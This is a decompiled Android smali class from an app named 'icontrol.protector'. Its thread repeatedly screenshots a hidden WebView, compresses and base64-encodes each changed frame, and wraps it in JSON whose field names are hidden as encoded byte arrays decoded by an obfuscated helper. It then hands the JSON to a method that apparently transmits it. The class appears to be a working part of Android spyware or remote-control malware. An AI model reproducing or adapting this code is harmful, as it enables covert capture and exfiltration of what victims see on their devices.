.class Lcom/icontrol/protector/HiddenBrowser$g;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/icontrol/protector/HiddenBrowser;->a(Landroid/content/Context;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic e:Landroid/content/Context;

.field final synthetic f:Lcom/icontrol/protector/HiddenBrowser;


# direct methods
.method constructor <init>(Lcom/icontrol/protector/HiddenBrowser;Landroid/content/Context;)V
    .locals 0

    iput-object p1, p0, Lcom/icontrol/protector/HiddenBrowser$g;->f:Lcom/icontrol/protector/HiddenBrowser;

    iput-object p2, p0, Lcom/icontrol/protector/HiddenBrowser$g;->e:Landroid/content/Context;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 8

    :cond_0
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    invoke-static {v0, v1}, Lcom/icontrol/protector/HiddenBrowser;->f(J)J

    const-wide/16 v0, 0x64

    :try_start_0
    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    const/4 v0, 0x0

    const/16 v1, 0x8

    :try_start_1
    iget-object v2, p0, Lcom/icontrol/protector/HiddenBrowser$g;->f:Lcom/icontrol/protector/HiddenBrowser;

    invoke-static {v2}, Lcom/icontrol/protector/HiddenBrowser;->g(Lcom/icontrol/protector/HiddenBrowser;)Z

    move-result v2

    if-nez v2, :cond_1

    goto/16 :goto_0

    :cond_1
    iget-object v2, p0, Lcom/icontrol/protector/HiddenBrowser$g;->f:Lcom/icontrol/protector/HiddenBrowser;

    invoke-static {v2}, Lcom/icontrol/protector/HiddenBrowser;->d(Lcom/icontrol/protector/HiddenBrowser;)Landroid/webkit/WebView;

    move-result-object v3

    invoke-virtual {v2, v3}, Lcom/icontrol/protector/HiddenBrowser;->m(Landroid/webkit/WebView;)Landroid/graphics/Bitmap;

    move-result-object v2

    const/16 v3, 0x15e

    const/16 v4, 0x28a

    const/4 v5, 0x1

    invoke-static {v2, v3, v4, v5}, Landroid/graphics/Bitmap;->createScaledBitmap(Landroid/graphics/Bitmap;IIZ)Landroid/graphics/Bitmap;

    move-result-object v2

    new-instance v3, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v3}, Ljava/io/ByteArrayOutputStream;-><init>()V

    sget-object v4, Landroid/graphics/Bitmap$CompressFormat;->WEBP:Landroid/graphics/Bitmap$CompressFormat;

    const/16 v6, 0x46

    invoke-virtual {v2, v4, v6, v3}, Landroid/graphics/Bitmap;->compress(Landroid/graphics/Bitmap$CompressFormat;ILjava/io/OutputStream;)Z

    invoke-virtual {v3}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v2

    invoke-static {v2, v0}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object v2

    iget-object v3, p0, Lcom/icontrol/protector/HiddenBrowser$g;->f:Lcom/icontrol/protector/HiddenBrowser;

    iget-object v3, v3, Lcom/icontrol/protector/HiddenBrowser;->e:Ljava/lang/String;

    invoke-virtual {v3, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v3

    if-nez v3, :cond_2

    iget-object v3, p0, Lcom/icontrol/protector/HiddenBrowser$g;->f:Lcom/icontrol/protector/HiddenBrowser;

    iput-object v2, v3, Lcom/icontrol/protector/HiddenBrowser;->e:Ljava/lang/String;

    new-instance v3, Lorg/json/JSONObject;

    invoke-direct {v3}, Lorg/json/JSONObject;-><init>()V

    const/4 v4, 0x4

    new-array v4, v4, [B

    fill-array-data v4, :array_0

    new-array v6, v1, [B

    fill-array-data v6, :array_1

    invoke-static {v4, v6}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v4

    const/4 v6, 0x6

    new-array v6, v6, [B

    fill-array-data v6, :array_2

    new-array v7, v1, [B

    fill-array-data v7, :array_3

    invoke-static {v6, v7}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v3, v4, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    const/4 v4, 0x3

    new-array v6, v4, [B

    fill-array-data v6, :array_4

    new-array v7, v1, [B

    fill-array-data v7, :array_5

    invoke-static {v6, v7}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v3, v6, v2}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    new-array v2, v4, [B

    fill-array-data v2, :array_6

    new-array v4, v1, [B

    fill-array-data v4, :array_7

    invoke-static {v2, v4}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v2

    new-array v4, v5, [B

    const/16 v5, 0x4d

    aput-byte v5, v4, v0

    new-array v5, v1, [B

    fill-array-data v5, :array_8

    invoke-static {v4, v5}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v3, v2, v4}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    invoke-virtual {v3}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object v2

    iget-object v3, p0, Lcom/icontrol/protector/HiddenBrowser$g;->f:Lcom/icontrol/protector/HiddenBrowser;

    iget-object v4, p0, Lcom/icontrol/protector/HiddenBrowser$g;->e:Landroid/content/Context;

    invoke-static {v3, v4, v2}, Lcom/icontrol/protector/HiddenBrowser;->i(Lcom/icontrol/protector/HiddenBrowser;Landroid/content/Context;Ljava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_0

    :catch_1
    move-exception v2

    const/16 v3, 0xa

    new-array v3, v3, [B

    fill-array-data v3, :array_9

    new-array v1, v1, [B

    fill-array-data v1, :array_a

    invoke-static {v3, v1}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    invoke-virtual {v2}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    :cond_2
    :goto_0
    iget-object v1, p0, Lcom/icontrol/protector/HiddenBrowser$g;->e:Landroid/content/Context;

    sget-object v2, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ce;->b0:Ljava/lang/String;

    invoke-static {v1, v2, v0}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/wy;->c(Landroid/content/Context;Ljava/lang/String;Z)Z

    move-result v0

    if-nez v0, :cond_0

    return-void

    :array_0
    .array-data 1
        0x31t
        0x16t
        0x56t
        0x65t
    .end array-data

    :array_1
    .array-data 1
        0x45t
        0x6ft
        0x26t
        0x0t
        -0x16t
        -0x71t
        -0x33t
        -0x69t
    .end array-data

    :array_2
    .array-data 1
        -0x44t
        -0x17t
        -0x14t
        0x2ft
        -0x78t
        -0x2ct
    .end array-data

    nop

    :array_3
    .array-data 1
        -0x35t
        -0x75t
        -0x72t
        0x5dt
        -0x19t
        -0x5dt
        0x28t
        0x16t
    .end array-data

    :array_4
    .array-data 1
        0x40t
        0x5et
        -0x29t
    .end array-data

    :array_5
    .array-data 1
        0x29t
        0x33t
        -0x50t
        0x42t
        -0x5dt
        -0x72t
        0x35t
        0x11t
    .end array-data

    :array_6
    .array-data 1
        -0x21t
        0x11t
        -0x1t
    .end array-data

    :array_7
    .array-data 1
        -0x44t
        0x64t
        -0x7bt
        0x5ct
        -0x4ct
        -0x50t
        -0x4dt
        0x35t
    .end array-data

    :array_8
    .array-data 1
        0x25t
        0x5dt
        -0x5at
        0x4ct
        0x37t
        -0x29t
        0x67t
        -0x7dt
    .end array-data

    :array_9
    .array-data 1
        0x69t
        0x47t
        -0x4ft
        0x3et
        0x17t
        -0x65t
        -0x73t
        -0x20t
        0x4dt
        0x47t
    .end array-data

    nop

    :array_a
    .array-data 1
        0x3bt
        0x22t
        -0x24t
        0x51t
        0x63t
        -0x2t
        -0x3ft
        -0x77t
    .end array-data
.end method
